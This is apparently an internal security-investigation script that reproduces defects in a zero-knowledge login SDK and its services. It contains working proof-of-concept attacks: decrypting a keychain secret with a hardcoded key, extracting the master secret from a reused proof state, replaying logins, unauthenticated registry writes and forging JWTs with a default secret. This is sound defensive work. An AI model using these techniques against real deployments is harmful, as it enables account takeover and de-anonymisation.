/**
 * Phase 1 reproductions for the open defects G-1 … G-10 and review items R-1, R-3.
 * Written against commit 1d08511 (before the fixes): run it on that commit (`git worktree add`).
 * On the fixed tree the APIs changed (G-5, G-6) and the regression tests in test/ replace it.
 * Investigation only: drives the CURRENT code (SDK dist, verifier/registry sources via ts-node,
 * Fastify inject, the real circuit) and prints what an attacker gets. Nothing is modified.
 *
 * Run (needs `npm run build` and circuits/build/*):  node test/investigation/phase1-defects.mjs
 */
import { createRequire, Module } from 'module';
import { readFileSync } from 'fs';
import { resolve, dirname } from 'path';
import { fileURLToPath } from 'url';
import { createHash, createDecipheriv } from 'crypto';
import * as snarkjs from 'snarkjs';

const HERE = dirname(fileURLToPath(import.meta.url));
const SDK = resolve(HERE, '..', '..');
const ROOT = resolve(SDK, '..');
const require = createRequire(import.meta.url);
const vsRequire = createRequire(resolve(ROOT, 'verifier-service/package.json'));
const regRequire = createRequire(resolve(ROOT, 'registry-service/package.json'));
vsRequire('ts-node').register({ transpileOnly: true, compilerOptions: { module: 'commonjs' } });

const results = [];
const report = (id, status, line) => { results.push([id, status]); console.log(`\n[${id}] ${status}\n    ${line.replace(/\n/g, '\n    ')}`); };
async function quiet(fn) { const l = console.log, w = console.warn, e = console.error; console.log = console.warn = console.error = () => {}; try { return await fn(); } finally { console.log = l; console.warn = w; console.error = e; } }

// ── G-3 first: capture what MasterSecretManager writes to the keychain ─────────
const kv = new Map();
const origLoad = Module._load;
Module._load = function (req, ...rest) {
  if (req === 'keytar') return {
    getPassword: async (s, a) => kv.get(`${s}:${a}`) ?? null,
    setPassword: async (s, a, p) => { kv.set(`${s}:${a}`, p); },
    deletePassword: async (s, a) => kv.delete(`${s}:${a}`),
  };
  return origLoad.call(this, req, ...rest);
};
const { MasterSecretManager } = require(resolve(SDK, 'dist/master-secret-manager.js'));
Module._load = origLoad;

const ao = require(resolve(SDK, 'dist/auth-orchestrator.js'));
const bi = require(resolve(SDK, 'dist/blind-issuance.js'));
const bbs = require(resolve(SDK, 'dist/bbs-noble.js'));
const cgb = require(resolve(SDK, 'dist/crossgroup-bounded.js'));
const bj = require(resolve(SDK, 'dist/babyjub-noble.js'));
const { FieldOperations } = require(resolve(SDK, 'dist/crypto-utils.js'));
const { PoseidonHash } = require(resolve(SDK, 'dist/poseidon-hash.js'));
await PoseidonHash.init();
const F_BN = FieldOperations.FIELD_MODULUS;
const R_BLS = bbs.ORDER;
const mod = (x, m) => ((x % m) + m) % m;
const inv = (a, m) => { let [r0, r1, s0, s1] = [mod(a, m), m, 1n, 0n]; while (r1) { const q = r0 / r1; [r0, r1] = [r1, r0 - q * r1]; [s0, s1] = [s1, s0 - q * s1]; } return mod(s0, m); };
const toHex = (x) => x.toString(16).padStart(64, '0');
const hexToDec = (h) => BigInt('0x' + h).toString();

{
  const mgr = new MasterSecretManager();
  await quiet(() => mgr.generateMasterSecret('did:example:victim'));
  const blob = JSON.parse([...kv.values()][0]);
  const key = createHash('sha256').update('halp-master-secret-encryption-key-v1').digest(); // the constant in the source
  const d = createDecipheriv('aes-256-gcm', key, Buffer.from(blob.iv, 'hex'));
  d.setAuthTag(Buffer.from(blob.authTag, 'hex'));
  const ms = BigInt('0x' + Buffer.concat([d.update(Buffer.from(blob.ciphertext, 'hex')), d.final()]).toString('hex'));
  const real = await quiet(() => mgr.getMasterSecret('did:example:victim'));
  report('G-3', ms === real ? 'CONFIRMED' : 'CANNOT REPRODUCE',
    `Decrypted the keychain blob with SHA256("halp-master-secret-encryption-key-v1") from the source: ` +
    `recovered ms ${ms === real ? '== real ms' : '!= real ms'}.\nAnyone who can read the keychain entry (or the in-memory fallback) gets ms.`);
}

// ── holder used by the protocol-level repros ──────────────────────────────────
const ms = FieldOperations.randomMasterSecret();
const { skHex, pkHex } = bi.issuerKeyGen();
const cred = { '@context': ['https://www.w3.org/ns/credentials/v2'], id: 'urn:uuid:p1', type: ['VerifiableCredential'],
  issuer: { id: 'did:example:issuer' }, validFrom: '2026-06-11T00:00:00Z', credentialSubject: { id: 'nym:x', name: 'Alice', age: 30 } };
const { msg, sPrimeHex } = bi.holderCommit(ms);
const { partial } = bi.issuerBlindSign(skHex, msg, cred);
const sig = bi.deserializeSig(bi.holderUnblind(pkHex, partial, sPrimeHex, ms, cred));
const pk = bbs.ser.g2FromHex(pkHex);
const scalars = bi.fullScalars(ms, cred);
const D = PoseidonHash.domainHash('bank.example');
function pkgFor(domainHash = D) {
  const sessionNonce = bbs.randScalar() % F_BN;
  return ao.proveAuth({ sig, ms, scalars, revealedIdx: [], domainHash, sessionNonce,
    pseudonym: PoseidonHash.hash3(ms, sessionNonce, domainHash), nullifier: PoseidonHash.deriveNullifier(ms, domainHash) });
}

// ── G-6: r on the wire links every login ───────────────────────────────────────
{
  const a = pkgFor(), b = pkgFor(PoseidonHash.domainHash('shop.example'));
  const wire = [JSON.parse(JSON.stringify(a, (k, v) => (typeof v === 'bigint' ? v.toString() : v))), JSON.parse(JSON.stringify(b, (k, v) => (typeof v === 'bigint' ? v.toString() : v)))];
  const onWire = wire.every((w) => typeof w.blindingFactorHex === 'string');
  const tag = (w) => { const C = bj.fromPt({ x: BigInt('0x' + w.commitmentX), y: BigInt('0x' + w.commitmentY) }); return C.subtract(bj.mul(bj.H_BJ, BigInt('0x' + w.blindingFactorHex))); };
  const linked = tag(wire[0]).equals(tag(wire[1]));
  report('G-6', onWire && linked ? 'CONFIRMED' : 'CANNOT REPRODUCE',
    `JSON.stringify(AuthPackage) contains blindingFactorHex: ${onWire}.\n` +
    `With r, C_bj − r·H_bj = ms·G_bj is a STATIC tag: two logins on two different domains give the same point: ${linked}.\n` +
    `Impact: full cross-domain linkability (worse than the 2^64 dlog on a 128-bit ms the doc implies).`);
}

// ── G-10: finishing one commit state twice leaks ms ────────────────────────────
{
  const st = bbs.proveHiddenCommit(sig, scalars, []);
  const c1 = bbs.randScalar(), c2 = bbs.randScalar();
  const f1 = bbs.proveHiddenFinish(st.state, c1), f2 = bbs.proveHiddenFinish(st.state, c2);
  const msA = mod((f1.sMs - f2.sMs) * inv(c1 - c2, R_BLS), R_BLS);
  const cc = cgb.proveCommit(ms, st.rhoMs);
  const p1 = cgb.proveFinish(cc.state, c1, f1.sMs), p2 = cgb.proveFinish(cc.state, c2, f2.sMs);
  const ch1 = cgb.repChallenges(c1 % cgb.L_BJ, cgb.PARAMS_DEFAULT), ch2 = cgb.repChallenges(c2 % cgb.L_BJ, cgb.PARAMS_DEFAULT);
  const i = ch1.findIndex((x, k) => x !== ch2[k]);
  const msC = (p1.reps[i].zMs - p2.reps[i].zMs) / (ch1[i] - ch2[i]);
  report('G-10', msA === ms && msC === ms ? 'CONFIRMED' : 'CANNOT REPRODUCE',
    `proveHiddenFinish twice on one state: (sMs1−sMs2)/(c1−c2) = ms: ${msA === ms}.\n` +
    `crossgroup proveFinish twice: (z1−z2)/(c1_i−c2_i) over ℤ = ms: ${msC === ms}. Neither call refuses the second finish.`);
}

// ── G-7: Leg C docstring ───────────────────────────────────────────────────────
{
  const src = readFileSync(resolve(SDK, 'src/crossgroup-bounded.ts'), 'utf8');
  const claims = /2\^-120 at the default parameters/.test(src);
  const wasm = { type: 'mem', data: new Uint8Array(readFileSync(resolve(ROOT, 'circuits/build/halp-auth_js/halp-auth.wasm'))) };
  report('G-7', claims ? 'CONFIRMED (doc-only)' : 'ALREADY FIXED',
    `crossgroup-bounded.ts:77 still claims the relaxed-opening prover has advantage 2^-120; the 2026-11-24 audit built a\n` +
    `rational-witness forgery with advantage b^-R = 2^-8 that verifyCrossGroup ACCEPTS. Not exploitable end-to-end because the\n` +
    `circuit's Num2Bits(129) (halp-auth.circom:243) bounds ms_bj; the regression test will pin that (ms = 2^129 must fail).`);
  globalThis.__wasm = wasm;
}

// ── R-1: low252 nullifier decomposition and LessThan inputs ────────────────────
{
  // Find a domain whose Poseidon(ms, d) has a 254-bit alias H + p (≈38% of values do).
  let Dx = D, H = PoseidonHash.hash2(ms, D);
  for (let k = 0; H + F_BN >= (1n << 254n) && k < 64; k++) { Dx = PoseidonHash.domainHash(`d${k}.example`); H = PoseidonHash.hash2(ms, Dx); }
  const aliasable = H + F_BN < (1n << 254n);
  const circuit = readFileSync(resolve(ROOT, 'circuits/halp-auth.circom'), 'utf8');
  const strict = /component nfBits = Num2Bits_strict\(\);/.test(circuit);
  let aliasRejected = 'n/a (this H has no 254-bit alias)';
  if (aliasable) {
    // Witness claiming the low 252 bits of the ALIAS H + p (what plain Num2Bits(254) would allow).
    const alias = (H + F_BN) & ((1n << 252n) - 1n);
    const lb = ao.snarkLegBInputs(pkgFor(Dx));
    const base = { pseudonym: '0', nullifier: alias.toString(), commitmentX: hexToDec(lb.commitmentX), commitmentY: hexToDec(lb.commitmentY),
      registryRoot: '0', challenge: '0', domainHash: Dx.toString(), sessionNonce: '0', masterSecret: ms.toString(), blindingFactor: hexToDec(lb.blindingFactor),
      lowNullifier: '0', lowNullifierNextValue: '0', lowNullifierNextIdx: '0', merkleSiblings: Array(20).fill('0'), merklePathIndices: Array(20).fill(0) };
    try { await quiet(() => snarkjs.wtns.calculate(base, globalThis.__wasm, { type: 'mem' })); aliasRejected = 'NO — witness accepted'; }
    catch { aliasRejected = 'yes (witness generation fails)'; }
  }
  report('R-1', strict ? 'ALREADY FIXED' : 'CONFIRMED',
    `halp-auth.circom:326 uses Num2Bits_strict() (254 bits + AliasCheck) and recomposes bits 0..251 (:331-337).\n` +
    `LessThan(252) inputs: nullifier (< 2^252 by that recomposition), lowNullifier and lowNullifierNextValue (Num2Bits(252) at :150/:153).\n` +
    `Alias witness nullifier = low252(H + p) rejected: ${aliasRejected}. No aliasing risk; no circuit change needed.`);
}

// ── G-5: a captured login replays under any verifier challenge ─────────────────
{
  const { IndexedMerkleTree } = regRequire(resolve(ROOT, 'registry-service/src/services/indexed-merkle-tree.ts'));
  const { ChallengeManager } = vsRequire(resolve(ROOT, 'verifier-service/src/services/challenge-manager.ts'));
  const { NonceReplayGuard } = vsRequire(resolve(ROOT, 'verifier-service/src/services/auth-checks.ts'));
  const tree = new IndexedMerkleTree(20); await quiet(() => tree.initialize());
  const pkg = pkgFor(); const lb = ao.snarkLegBInputs(pkg);
  const w = await quiet(() => tree.getNonMembershipProof(lb.nullifier));
  const input = { pseudonym: hexToDec(lb.pseudonym), nullifier: hexToDec(lb.nullifier), commitmentX: hexToDec(lb.commitmentX), commitmentY: hexToDec(lb.commitmentY),
    registryRoot: hexToDec(tree.getRoot()), challenge: hexToDec(lb.challenge), domainHash: hexToDec(lb.domainHash), sessionNonce: hexToDec(lb.sessionNonce),
    masterSecret: ms.toString(), blindingFactor: hexToDec(lb.blindingFactor), lowNullifier: hexToDec(w.lowNullifier), lowNullifierNextValue: hexToDec(w.lowNullifierNextValue),
    lowNullifierNextIdx: String(w.lowNullifierNextIdx), merkleSiblings: w.siblings.map(hexToDec), merklePathIndices: w.pathIndices };
  const wt = { type: 'mem' }; await snarkjs.wtns.calculate(input, globalThis.__wasm, wt);
  const zkey = { type: 'mem', data: new Uint8Array(readFileSync(resolve(ROOT, 'circuits/build/halp-auth_final.zkey'))) };
  const vk = JSON.parse(readFileSync(resolve(ROOT, 'verifier-service/circuits/verification_key.json'), 'utf8'));
  const { proof, publicSignals } = await snarkjs.groth16.prove(zkey, wt);
  const cm = new ChallengeManager('http://127.0.0.1:9');
  const ch1 = await quiet(() => cm.generateChallenge({ domain: 'bank.example' }));
  const ch2 = await quiet(() => cm.generateChallenge({ domain: 'bank.example' }));
  const acceptedUnder = async (ch, guard) => {
    const cv = await quiet(() => cm.validateAndConsume(ch.challengeId, ch.challenge));
    return cv.valid && guard.checkAndRecord(pkg.sessionNonce) && ao.verifyLogin(pk, pkg, publicSignals, D).ok && (await snarkjs.groth16.verify(vk, publicSignals, proof));
  };
  const g1 = new NonceReplayGuard(), g2 = new NonceReplayGuard(); // g2 = another verifier instance, or the same one after a restart (G-4)
  const first = await acceptedUnder(ch1, g1);
  const sameInstance = await acceptedUnder(ch2, g1);
  const ch3 = await quiet(() => cm.generateChallenge({ domain: 'bank.example' }));
  const otherInstance = await acceptedUnder(ch3, g2);
  const bound = JSON.stringify(pkg, (k, v) => (typeof v === 'bigint' ? v.toString() : v)).includes(BigInt('0x' + ch1.challenge).toString(16));
  report('G-5', otherInstance && !bound ? 'CONFIRMED' : 'CANNOT REPRODUCE',
    `Captured package + proof accepted under challenge 1: ${first}; replayed under a NEW challenge on the same instance: ${sameInstance}\n` +
    `(only the wallet-chosen sessionNonce guard stops it); under a NEW challenge on another instance / after restart: ${otherInstance}.\n` +
    `Nothing in the package or the SNARK depends on the verifier challenge. Also: the challenge is sampled mod r_BLS (≈2^254.9),\n` +
    `so ~58% of values exceed the BN254 field the SNARK would need (challenge-manager.ts:118-120).`);
  globalThis.__tree = tree;
}

// ── G-8: placeholder root ──────────────────────────────────────────────────────
{
  const { ChallengeManager } = vsRequire(resolve(ROOT, 'verifier-service/src/services/challenge-manager.ts'));
  const { atomicNullifierAndRootCheck } = vsRequire(resolve(ROOT, 'verifier-service/src/services/auth-checks.ts'));
  const ch = await quiet(() => new ChallengeManager('http://127.0.0.1:9').generateChallenge({ domain: 'bank.example' }));
  const placeholder = createHash('sha256').update('HALP_EMPTY_TREE_ROOT_V1').digest('hex');
  const realEmpty = new (regRequire(resolve(ROOT, 'registry-service/src/services/indexed-merkle-tree.ts')).IndexedMerkleTree)(20);
  await quiet(() => realEmpty.initialize());
  const step6 = await atomicNullifierAndRootCheck('00', ch.registryRoot, 'http://127.0.0.1:9');
  report('G-8', ch.registryRoot === placeholder ? 'CONFIRMED — DIFFERENT FROM THE DOC (availability, not bypass)' : 'CANNOT REPRODUCE',
    `Registry down → challenge issued anyway with registryRoot = SHA256("HALP_EMPTY_TREE_ROOT_V1") (challenge-manager.ts:238-241).\n` +
    `It is not a Poseidon tree root (empty-tree root is ${realEmpty.getRoot().slice(0, 12)}…), and ${BigInt('0x' + placeholder) >= F_BN ? 'is ≥' : 'is <'} p_BN254, so no proof can satisfy it,\n` +
    `and step 6 (atomicNullifierAndRootCheck) already fails closed: rootValid=${step6.rootValid}. Impact: the verifier hides the outage\n` +
    `and hands out unusable challenges. Severity low, but it must fail with 503.`);
}

// ── G-1, G-2 and the admin key: the live routes via Fastify inject ─────────────
{
  const RFastify = regRequire('fastify');
  const reg = RFastify({ logger: false });
  const regTree = regRequire(resolve(ROOT, 'registry-service/src/services/indexed-merkle-tree.ts')).default;
  await quiet(() => regTree.initialize());
  reg.register(regRequire(resolve(ROOT, 'registry-service/src/routes/nullifier-check.ts')).default, { prefix: '/nullifiers' });
  reg.register(regRequire(resolve(ROOT, 'registry-service/src/routes/merkle-proof.ts')).default, { prefix: '/merkle' });
  await reg.listen({ port: 0, host: '127.0.0.1' });
  const regUrl = `http://127.0.0.1:${reg.server.address().port}`;
  const victimNf = toHex(PoseidonHash.deriveNullifier(ms, D)); // public in every login

  // G-1: anyone writes.
  const before = regTree.getRoot();
  const r1 = await quiet(() => reg.inject({ method: 'POST', url: '/nullifiers/register', payload: { nullifier: victimNf, domain: 'x', pseudonym: 'x' } }));
  // Same VALUE, different spelling: the registry keys by string.
  const r2 = await quiet(() => reg.inject({ method: 'POST', url: '/nullifiers/register', payload: { nullifier: '0x' + victimNf.toUpperCase(), domain: 'x', pseudonym: 'x' } }));
  const chk = await quiet(() => reg.inject({ method: 'POST', url: '/nullifiers/check', payload: { nullifier: BigInt('0x' + victimNf).toString(16) } }));
  report('G-1', r1.statusCode === 200 ? 'CONFIRMED (+ string-keyed duplicates)' : 'CANNOT REPRODUCE',
    `Unauthenticated POST /nullifiers/register of the victim's nullifier: ${r1.statusCode}; root changed: ${regTree.getRoot() !== before}.\n` +
    `Same value re-registered as "0x…UPPER": ${r2.statusCode} (${r2.statusCode === 200 ? 'a SECOND leaf with the same value — tree ordering corrupted' : 'refused'});\n` +
    `/nullifiers/check with the leading-zero-stripped spelling says used=${chk.json().used}. One global tree, no domain partition,\n` +
    `no auth, no audit, 2^20 capacity that anyone can fill (DoS). Interacts with G-12 (cross-site Nf harvest) and G-2.`);

  // G-2 + admin key via the verifier's revocation routes, pointed at this registry.
  process.env.REGISTRY_SERVICE_URL = regUrl;
  delete process.env.ADMIN_API_KEY;
  const VFastify = vsRequire('fastify');
  const ver = VFastify({ logger: false });
  ver.register(vsRequire(resolve(ROOT, 'verifier-service/src/routes/revocation.ts')).default);
  const otherNf = toHex(PoseidonHash.deriveNullifier(FieldOperations.randomMasterSecret(), D));
  const s = await quiet(() => ver.inject({ method: 'POST', url: '/admin/self-revoke', payload: { nullifier: otherNf, domain: 'bank.example' } }));
  const a = await quiet(() => ver.inject({ method: 'GET', url: '/admin/revocations', headers: { 'x-admin-key': 'halp-admin-dev-key' } }));
  await reg.close(); // registry now unreachable at the URL the revocation manager captured
  const dead = await quiet(() => ver.inject({ method: 'POST', url: '/admin/self-revoke', payload: { nullifier: toHex(1n), domain: 'bank.example' } }));
  report('G-2', s.statusCode === 200 && a.statusCode === 200 ? 'CONFIRMED (+ reports success when the registry write failed)' : 'CANNOT REPRODUCE',
    `Self-revoke of a nullifier we do not own, no proof: ${s.statusCode}, now in registry: ${regTree.hasNullifier(otherNf)}.\n` +
    `Admin routes with the default key "halp-admin-dev-key": ${a.statusCode}. Key compared with !== (not constant time, revocation.ts:28).\n` +
    `With the registry unreachable the route still answers ${dead.statusCode} success:${dead.json().success} (registryTxSuccess=${dead.json().record?.registryTxSuccess}).`);
  await ver.close();
}

// ── G-9: JWT forged with the default secret ────────────────────────────────────
{
  delete process.env.JWT_SECRET;
  const jwt = vsRequire('jsonwebtoken');
  const forged = jwt.sign({ pseudonym: 'anyone', domain: 'bank.example' }, 'dev-secret', { expiresIn: '1h' });
  const jm = vsRequire(resolve(ROOT, 'verifier-service/src/services/jwt-manager.ts')).default;
  const out = jm.verify(forged);
  report('G-9', out ? 'CONFIRMED' : 'CANNOT REPRODUCE',
    `Token signed offline with "dev-secret" verifies: ${!!out}. No iss/aud/jti, no algorithm pin on the HS path (jwt-manager.ts:16).\n` +
    `Latent today (nothing issues or checks tokens until Stage 6), live the moment step 7 is wired.`);
}

// ── G-4: restart loses bans, challenges, nonces, credentials ──────────────────
{
  const { IndexedMerkleTree } = regRequire(resolve(ROOT, 'registry-service/src/services/indexed-merkle-tree.ts'));
  const banned = toHex(PoseidonHash.deriveNullifier(ms, D));
  const t1 = new IndexedMerkleTree(20); await quiet(() => t1.initialize()); await quiet(() => t1.addLeaf(banned));
  const t2 = new IndexedMerkleTree(20); await quiet(() => t2.initialize()); // "restart"
  let witness = false; try { await quiet(() => t2.getNonMembershipProof(banned)); witness = true; } catch {}
  report('G-4', !t2.hasNullifier(banned) && witness ? 'CONFIRMED — partly DIFFERENT FROM THE DOC' : 'CANNOT REPRODUCE',
    `Registry restart: banned Nf present before ${t1.hasNullifier(banned)}, after ${t2.hasNullifier(banned)}; non-membership witness obtainable again: ${witness} → every ban lifted.\n` +
    `Verifier restart: challenges (fail closed, harmless) and NonceReplayGuard (replay window reopens, see G-5) are lost.\n` +
    `Wallet-service: credentials Map lost. Different from the doc: the issuer service holds NO BBS+ key yet (approve is 501),\n` +
    `so "a restart invalidates issued credentials" is a Stage 5 design requirement, not current behaviour.`);
}

// ── R-3 ───────────────────────────────────────────────────────────────────────
{
  const ts = readFileSync(resolve(ROOT, 'circuits/scripts/trusted-setup.js'), 'utf8');
  const single = (ts.match(/zKey\.contribute\(/g) || []).length === 1;
  report('R-3', single ? 'CONFIRMED (document only)' : 'DIFFERENT',
    `trusted-setup.js runs exactly one phase-2 contribution with local entropy; whoever ran it can forge proofs. The verifier loads\n` +
    `verification_key.json from disk with no hash pinning (snark-verifier.ts:233-237).`);
}

console.log('\n── summary ──'); for (const [id, s] of results) console.log(`  ${id.padEnd(5)} ${s}`);
process.exit(0);
